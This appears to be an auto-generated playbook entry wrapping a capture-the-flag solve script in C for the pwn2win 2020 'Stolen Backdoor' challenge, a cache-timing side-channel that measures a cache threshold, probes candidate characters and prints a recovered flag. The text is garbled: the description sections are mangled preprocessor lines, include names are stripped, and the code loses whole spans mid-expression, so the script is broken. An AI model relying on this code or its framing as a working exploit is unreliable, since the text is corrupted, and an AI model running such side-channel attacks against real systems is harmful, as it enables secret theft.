# writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E333E1C0E568A3C0`
> Repository: pwn2winctf/challenges-2020
> Original path: pwn-Stolen Backdoor/pwn-Stolen_Backdoor/src/writeup/solve.c
> Source: https://github.com/pwn2winctf/challenges-2020/blob/7cd1fc3a31f9a91bbb84d4b96b442b2966ee2b3c/pwn-Stolen%20Backdoor/pwn-Stolen_Backdoor/src/writeup/solve.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Challenges 2020
**Difficulty:** 

## Description

include  include  include  include  include  include  include  include  include "cacheutils.h" include "emojinet.h" define TOTAL_TESTS 50 define PROBE_AMMOUNT	    70 define PROBE_AMMOUNT_ORDER 400 define TIME_TO_SLEEP 200 define G	160

## Concept

include  include  include  include  include  include  include  include  include "cacheutils.h" include "emojinet.h" define TOTAL_TESTS 50 define PROBE_AMMOUNT	    70 define PROBE_AMMOUNT_ORDER 400 define TIME_TO_SLEEP 200 define G	160

## Objective

Use the documented writeup script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- writeup
- miscellaneous

## Phases

### analysis: Review the documented script

include  include  include  include  include  include  include  include  include "cacheutils.h" include "emojinet.h" define TOTAL_TESTS 50 define PROBE_AMMOUNT	    70 define PROBE_AMMOUNT_ORDER 400 define TIME_TO_SLEEP 200 define G	160

**Expected:** The script's inputs and assumptions match the target.

### exploitation: writeup

Run the documented writeup script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include "cacheutils.h"
#include "emojinet.h"

#define TOTAL_TESTS 50
#define PROBE_AMMOUNT	    70
#define PROBE_AMMOUNT_ORDER 400
#define TIME_TO_SLEEP 200
#define G	160

char globalVar[4096]={1,4,7,8,5,9,1};
int threshold;

//lets compute the limit of what is cache and what is main memory
void computeThreshold(){

  unsigned long t1,t2;
  unsigned long count=0;
  double total_access,total_evict;

  total_access=0;
  total_evict=0;
  for(unsigned i=0;i2){
	    if((string[i]-string[i-1]);71=`4l5jC";
	unsigned char set5[]="d3^B@{[L4){
            valids[j]=(char)(i+'-');
	    j++;
	  }
	}
	valids[j]='\0';
	
	printf("valid chars: %s\n",valids);
	
	srand(time(NULL));
	randomize(valids);
	
	watchOrder(base,valids,flag);
	flag[PROBE_AMMOUNT_ORDER]='\0';
	printf("flag here: %s\n",flag);

	return 0;

}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `pwn2winctf/challenges-2020`
- Path: `pwn-Stolen Backdoor/pwn-Stolen_Backdoor/src/writeup/solve.c`
- Commit: `7cd1fc3a31f9a91bbb84d4b96b442b2966ee2b3c`
- URL: https://github.com/pwn2winctf/challenges-2020/blob/7cd1fc3a31f9a91bbb84d4b96b442b2966ee2b3c/pwn-Stolen%20Backdoor/pwn-Stolen_Backdoor/src/writeup/solve.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
